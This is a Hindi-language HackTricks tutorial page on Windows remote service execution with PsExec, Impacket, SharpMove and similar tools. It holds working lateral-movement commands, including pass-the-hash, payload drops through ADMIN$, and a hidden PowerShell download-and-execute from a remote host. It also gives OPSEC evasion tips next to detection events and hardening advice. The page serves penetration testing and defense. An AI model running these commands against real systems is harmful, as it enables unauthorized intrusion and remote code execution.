# <span class="translation-source-anchor" id="remote-service-execution-psexec-winexec-scexec-smbexec-scmexec"></span>रिमोट सर्विस एक्ज़ीक्यूशन (PsExec, WinExec, ScExec, SMBExec, SCMExec)

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-do-they-work"></span>ये कैसे काम करते हैं

ये तकनीकें लक्ष्य होस्ट पर कमांड चलाने के लिए SMB/RPC के ज़रिए दूरस्थ रूप से Windows Service Control Manager (SCM) का दुरुपयोग करती हैं। Service Control Manager Remote Protocol (SCMR), दूरस्थ कंप्यूटर पर Windows सेवाओं को कॉन्फ़िगर और नियंत्रित करने के लिए RPC-आधारित इंटरफ़ेस है। पर्याप्त अनुमतियों के साथ, ऑपरेटर ऐसी सेवा बना या फिर से कॉन्फ़िगर कर सकता है जिसके बाइनरी पाथ में कोई कमांड हो, और फिर उसे दूरस्थ रूप से चलाने के लिए सेवा शुरू कर सकता है।<sup>[[5]](#references)</sup> आम तौर पर प्रक्रिया यह होती है:

1. SMB/RPC (TCP/445) के ज़रिए लक्ष्य से प्रमाणित करें; अगर चुने गए वैरिएंट को फ़ाइल वहाँ रखने या आउटपुट प्राप्त करने की ज़रूरत हो, तो ADMIN$ शेयर का उपयोग करें।
2. एक्ज़ीक्यूटेबल कॉपी करें या ऐसी LOLBAS कमांड लाइन निर्दिष्ट करें जिसे सेवा चलाएगी।
3. उस कमांड या बाइनरी की ओर संकेत करने वाली सेवा, SCM (MS-SCMR के ज़रिए \PIPE\svcctl) के माध्यम से दूरस्थ रूप से बनाएँ।
4. पेलोड चलाने के लिए सेवा शुरू करें और चाहें तो नामित पाइप के ज़रिए stdin/stdout कैप्चर करें।
5. सेवा रोकें और सफ़ाई करें (सेवा तथा छोड़ी गई बाइनरी हटाएँ)।

Requirements/prereqs:
- लक्ष्य पर स्थानीय प्रशासक (SeCreateServicePrivilege) या लक्ष्य पर सेवा बनाने के स्पष्ट अधिकार।
- SMB (445) तक पहुँच होनी चाहिए और होस्ट फ़ायरवॉल से Remote Service Management की अनुमति होनी चाहिए; फ़ाइल रखने या आउटपुट प्राप्त करने के लिए ADMIN$ का उपयोग करने वाले वैरिएंट के लिए ADMIN$ उपलब्ध होना चाहिए।
- UAC Remote Restrictions: स्थानीय खातों के साथ, टोकन फ़िल्टरिंग नेटवर्क पर व्यवस्थापक पहुँच रोक सकती है, जब तक कि अंतर्निहित Administrator खाते का उपयोग न हो या LocalAccountTokenFilterPolicy=1 सेट न हो।
- Kerberos बनाम NTLM: होस्टनाम/FQDN का उपयोग करने पर Kerberos सक्षम होता है; IP से कनेक्ट करने पर अक्सर NTLM पर जाना पड़ता है (और सख़्त सुरक्षा वाले परिवेशों में इसे रोका जा सकता है)।

अगर कोई सेवा खाता निर्दिष्ट नहीं है, तो `CreateService` `LocalSystem` का उपयोग करता है, जिसे स्थानीय स्तर पर व्यापक विशेषाधिकार प्राप्त होते हैं। यह सफल SCM एक्ज़ीक्यूशन के गंभीर प्रभाव को समझाता है। इससे UAC या Microsoft Defender अपने-आप बंद नहीं होते: कॉलर को अब भी दूरस्थ SCM अधिकारों की ज़रूरत होती है, और एंडपॉइंट नियंत्रण सेवा या पेलोड की जाँच कर सकते हैं या उन्हें रोक सकते हैं।<sup>[[7]](#references)</sup><sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="manual-scexecwinexec-via-scexe"></span>sc.exe के ज़रिए मैन्युअल ScExec/WinExec

नीचे सेवा बनाने का एक न्यूनतम तरीका दिखाया गया है। सेवा इमेज, छोड़ी गई EXE या cmd.exe अथवा powershell.exe जैसे LOLBAS हो सकती है।

```cmd
:: Execute a one-liner without dropping a binary
sc.exe \\TARGET create HTSvc binPath= "cmd.exe /c whoami > C:\\Windows\\Temp\\o.txt" start= demand
sc.exe \\TARGET start HTSvc
sc.exe \\TARGET delete HTSvc

:: Drop a payload to ADMIN$ and execute it (example path)
copy payload.exe \\TARGET\ADMIN$\Temp\payload.exe
sc.exe \\TARGET create HTSvc binPath= "C:\\Windows\\Temp\\payload.exe" start= demand
sc.exe \\TARGET start HTSvc
sc.exe \\TARGET delete HTSvc
```

Notes:
- गैर-सेवा EXE शुरू करने पर टाइमआउट त्रुटि की अपेक्षा करें; एक्ज़ीक्यूशन फिर भी होता है।
- OPSEC के लिहाज़ से अधिक सुरक्षित रहने के लिए, फ़ाइलरहित कमांड (cmd /c, powershell -enc) को प्राथमिकता दें या छोड़ी गई फ़ाइलें हटा दें।

अधिक विस्तृत चरण यहाँ पाएँ: https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-2-psexec-and-services/<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="tooling-and-examples"></span>टूल और उदाहरण

### <span class="translation-source-anchor" id="sysinternals-psexecexe"></span>सिसइंटर्नल्स PsExec.exe

- क्लासिक एडमिन टूल, जो SMB का उपयोग करके PSEXESVC.exe को ADMIN$ में कॉपी करता है, एक अस्थायी सेवा (डिफ़ॉल्ट नाम PSEXESVC) इंस्टॉल करता है और नामित पाइप के ज़रिए I/O को प्रॉक्सी करता है।
- उपयोग के उदाहरण:<sup>[[1]](#references)</sup>

```cmd
:: Interactive SYSTEM shell on remote host
PsExec64.exe -accepteula \\HOST -s -i cmd.exe

:: Run a command as a specific domain user
PsExec64.exe -accepteula \\HOST -u DOMAIN\user -p 'Passw0rd!' cmd.exe /c whoami /all

:: Customize the service name for OPSEC (-r)
PsExec64.exe -accepteula \\HOST -r WinSvc$ -s cmd.exe /c ipconfig
```

- आप WebDAV के ज़रिए सीधे Sysinternals Live से लॉन्च कर सकते हैं:

```cmd
\\live.sysinternals.com\tools\PsExec64.exe -accepteula \\HOST -s cmd.exe /c whoami
```

OPSEC
- सेवा इंस्टॉल/अनइंस्टॉल इवेंट दर्ज होते हैं (यदि -r का उपयोग न किया गया हो, तो सेवा का नाम अक्सर PSEXESVC होता है) और निष्पादन के दौरान C:\Windows\PSEXESVC.exe बनता है।

### <span class="translation-source-anchor" id="impacket-psexecpy-psexec-like"></span>Impacket psexec.py (PsExec जैसा)

- इसमें RemCom जैसी एम्बेडेड सेवा का उपयोग होता है। ADMIN$ के ज़रिए एक अस्थायी सेवा बाइनरी (आमतौर पर रैंडम नाम वाली) कॉपी की जाती है, एक सेवा बनाई जाती है (डिफ़ॉल्ट नाम अक्सर RemComSvc होता है) और नामित पाइप के ज़रिए I/O को प्रॉक्सी किया जाता है।

```bash
# Password auth
psexec.py DOMAIN/user:Password@HOST cmd.exe

# Pass-the-Hash
psexec.py -hashes LMHASH:NTHASH DOMAIN/user@HOST cmd.exe

# Kerberos (use tickets in KRB5CCNAME)
psexec.py -k -no-pass -dc-ip 10.0.0.10 DOMAIN/user@host.domain.local cmd.exe

# Change service name and output encoding
psexec.py -service-name HTSvc -codec utf-8 DOMAIN/user:Password@HOST powershell -nop -w hidden -c "iwr http://10.10.10.1/a.ps1|iex"
```

Kali पर, Impacket के उदाहरण `/usr/share/doc/python3-impacket/examples/` में हो सकते हैं। यदि पासवर्ड नहीं दिया जाता, तो टूल उसका संकेत देता है। Impacket का `-k` NTLM के बजाय Kerberos प्रमाणीकरण का अनुरोध करता है, जिसमें आमतौर पर मौजूदा क्रेडेंशियल कैश या दिए गए क्रेडेंशियल का उपयोग होता है।

```bash
#If no password is provided, it will be prompted
./psexec.py [[domain/]username[:password]@]<targetName or address>
./psexec.py -hashes <LM:NT> administrator@10.10.10.103 #Pass-the-Hash
psexec \\192.168.122.66 -u Administrator -p 123456Ww
psexec \\192.168.122.66 -u Administrator -p '<password>' # Sysinternals PsExec password authentication
```

आर्टिफ़ैक्ट
- C:\Windows\ में अस्थायी EXE (8 रैंडम अक्षर)। यदि इसे बदला न जाए, तो सेवा का डिफ़ॉल्ट नाम RemComSvc होता है।

### Impacket smbexec.py (SMBExec)

- यह एक अस्थायी सेवा बनाता है, जो cmd.exe शुरू करती है और I/O के लिए नामित पाइप का उपयोग करती है। आमतौर पर पूरा EXE पेलोड कॉपी करने से बचता है; कमांड का निष्पादन अर्ध-इंटरैक्टिव होता है।

```bash
smbexec.py DOMAIN/user:Password@HOST
smbexec.py -hashes LMHASH:NTHASH DOMAIN/user@HOST
```

### <span class="translation-source-anchor" id="sharplateral-and-sharpmove"></span>SharpLateral और SharpMove

- [SharpLateral](https://github.com/mertdas/SharpLateral) (C#) सेवा-आधारित निष्पादन सहित, पार्श्व गति के कई तरीके लागू करता है।

```cmd
SharpLateral.exe redexec HOSTNAME C:\\Users\\Administrator\\Desktop\\malware.exe.exe malware.exe ServiceName
```

- [SharpMove](https://github.com/0xthirteen/SharpMove) SCM और Windows के कई अन्य तरीकों के ज़रिए प्रमाणीकृत रिमोट निष्पादन का समर्थन करता है, जिनमें सेवा में बदलाव/सेवा बनाना भी शामिल है।

```cmd
SharpMove.exe action=modsvc computername=remote.host.local command="C:\windows\temp\payload.exe" amsi=true servicename=TestService
SharpMove.exe action=startservice computername=remote.host.local servicename=TestService
```

- आप अलग-अलग बैकएंड (psexec/smbexec/wmiexec) के ज़रिए निष्पादन के लिए CrackMapExec का भी उपयोग कर सकते हैं:

```bash
cme smb HOST -u USER -p PASS -x "whoami" --exec-method psexec
cme smb HOST -u USER -H NTHASH -x "ipconfig /all" --exec-method smbexec
```

#### <span class="translation-source-anchor" id="scmexec-with-sharpmove"></span>SharpMove के साथ SCMExec

SCM कार्रवाई `WindowsDebug` नाम की सेवा बनाती है और उसे रिमोट होस्ट पर पहले से मौजूद पेलोड की ओर इंगित करती है।<sup>[[6]](#references)</sup>

```powershell
SharpMove.exe action=scm computername=remote.host.local command="C:\windows\temp\payload.exe" servicename=WindowsDebug amsi=true
```

## <span class="translation-source-anchor" id="opsec-detection-and-artifacts"></span>OPSEC, पहचान और आर्टिफ़ैक्ट

PsExec जैसी तकनीकों का उपयोग करते समय होस्ट/नेटवर्क पर आम तौर पर दिखने वाले आर्टिफ़ैक्ट:
- उपयोग किए गए एडमिन खाते के लिए लक्ष्य पर Security 4624 (Logon Type 3) और 4672 (Special Privileges)।
- Security 5140/5145 File Share और File Share Detailed इवेंट, जिनमें ADMIN$ तक पहुँचने और सेवा बाइनरी (जैसे PSEXESVC.exe या 8 रैंडम अक्षरों वाला .exe) बनाने/लिखने का विवरण होता है।
- लक्ष्य पर सेवा इंस्टॉल होने के लिए Service Control Manager से **System** 7045: जैसे PSEXESVC, RemComSvc या कस्टम नाम (`-r` / `-service-name`)। इससे साबित होता है कि सेवा इंस्टॉल हुई थी, यह नहीं कि उसकी इमेज चली थी। उपलब्ध होने पर इसके टाइमस्टैम्प और इमेज पाथ का मिलान प्रोसेस इवेंट या मेल खाने वाली सर्विस-इमेज प्रीफ़ेच प्रविष्टि से करें।<sup>[[4]](#references)</sup>
- Sysmon 1 (Process Create) के लिए services.exe या सर्विस इमेज, 3 (Network Connect), C:\Windows\ में 11 (File Create), 17/18 (Pipe Created/Connected)—जैसे \\.\pipe\psexesvc, \\.\pipe\remcom_*, या इनके रैंडमाइज़ किए गए समकक्ष।
- Sysinternals EULA के लिए रजिस्ट्री आर्टिफैक्ट: ऑपरेटर होस्ट पर HKCU\Software\Sysinternals\PsExec\EulaAccepted=0x1 (यदि दबाया न गया हो)।

खोज के विचार
- ऐसे सर्विस इंस्टॉल पर अलर्ट करें जिनमें ImagePath में cmd.exe /c, powershell.exe या TEMP लोकेशन शामिल हों।
- उन प्रोसेस निर्माणों की तलाश करें जिनमें ParentImage C:\Windows\PSEXESVC.exe हो, या services.exe के ऐसे चाइल्ड हों जो LOCAL SYSTEM के रूप में शेल चला रहे हों।
- -stdin/-stdout/-stderr पर समाप्त होने वाले नामित पाइप या PsExec क्लोन के प्रसिद्ध पाइप नामों को फ़्लैग करें।

## <span class="translation-source-anchor" id="troubleshooting-common-failures"></span>आम समस्याओं का निवारण
- सर्विस बनाते समय Access is denied (5): आप वास्तव में लोकल एडमिन नहीं हैं, लोकल खातों के लिए UAC रिमोट प्रतिबंध लागू हैं, या सर्विस बाइनरी पाथ पर EDR की छेड़छाड़-सुरक्षा सक्रिय है।
- `The network path was not found (53)` या ADMIN$ से कनेक्ट नहीं हो सका: फ़ायरवॉल SMB/RPC को ब्लॉक कर रहा है या एडमिन शेयर अक्षम हैं।
- Kerberos विफल होता है, लेकिन NTLM ब्लॉक है: IP के बजाय होस्टनेम/FQDN से कनेक्ट करें, सही SPN सुनिश्चित करें, या Impacket इस्तेमाल करते समय टिकटों के साथ -k/-no-pass दें।
- सर्विस शुरू होने का समय समाप्त हो जाता है, लेकिन पेलोड चल चुका होता है: यदि यह असली सर्विस बाइनरी नहीं है, तो यह अपेक्षित है; आउटपुट को फ़ाइल में कैप्चर करें या लाइव I/O के लिए smbexec का उपयोग करें।

## <span class="translation-source-anchor" id="hardening-notes"></span>सुरक्षा मज़बूत करने संबंधी नोट
- Windows 11 24H2 और Windows Server 2025 में डिफ़ॉल्ट रूप से आउटबाउंड (और Windows 11 में इनबाउंड) कनेक्शन के लिए SMB साइनिंग आवश्यक है। इससे वैध क्रेडेंशियल के साथ PsExec का वैध उपयोग प्रभावित नहीं होता, लेकिन बिना हस्ताक्षर वाले SMB रिले दुरुपयोग को रोका जाता है और उन डिवाइस पर असर पड़ सकता है जो साइनिंग का समर्थन नहीं करते।<sup>[[2]](#references)</sup>
- नया SMB क्लाइंट NTLM ब्लॉक (Windows 11 24H2/Server 2025) IP या गैर-Kerberos सर्वर से कनेक्ट करते समय NTLM फ़ॉलबैक को रोक सकता है। मज़बूत सुरक्षा वाले परिवेशों में इससे NTLM-आधारित PsExec/SMBExec काम नहीं करेगा; Kerberos (होस्टनेम/FQDN) का उपयोग करें या वैध आवश्यकता होने पर अपवाद कॉन्फ़िगर करें।<sup>[[2]](#references)</sup>
- न्यूनतम विशेषाधिकार का सिद्धांत: लोकल एडमिन सदस्यता कम से कम रखें, Just-in-Time/Just-Enough Admin को प्राथमिकता दें, LAPS लागू करें, और 7045 सर्विस इंस्टॉल पर निगरानी/अलर्ट करें।

## <span class="translation-source-anchor" id="see-also"></span>यह भी देखें

- WMI-आधारित रिमोट निष्पादन (अक्सर अधिक फ़ाइलरहित):

{{#ref}}
./wmiexec.md
{{#endref}}

- WinRM-आधारित रिमोट निष्पादन:

{{#ref}}
./winrm.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [PsExec - Sysinternals | Microsoft Learn](https://learn.microsoft.com/sysinternals/downloads/psexec)
- [2] [Windows Server 2025 और Windows 11 में SMB सुरक्षा मज़बूत करना](https://techcommunity.microsoft.com/blog/filecab/smb-security-hardening-in-windows-server-2025--windows-11/4226591)
- [3] [क्रेडेंशियल का उपयोग करके Windows मशीनों पर नियंत्रण पाना - भाग 2 (PSExec और Services)](https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-2-psexec-and-services/)
- [4] [Microsoft – सिस्टम इवेंट लॉग का उपयोग करके अनपेक्षित रीबूट का निवारण](https://learn.microsoft.com/en-us/troubleshoot/windows-server/performance/troubleshoot-unexpected-reboots-system-event-logs)
- [5] [Microsoft Open Specifications - Service Control Manager Remote Protocol का अवलोकन](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-scmr/d5bd5712-fa64-44bf-9433-3651f6a5ce97)
- [6] [GitHub - SharpMove](https://github.com/0xthirteen/SharpMove)
- [7] [Microsoft Learn - LocalSystem खाता](https://learn.microsoft.com/en-us/windows/win32/services/localsystem-account)
- [8] [Microsoft Learn - `CreateService` फ़ंक्शन](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicea)

{{#include ../../banners/hacktricks-training.md}}
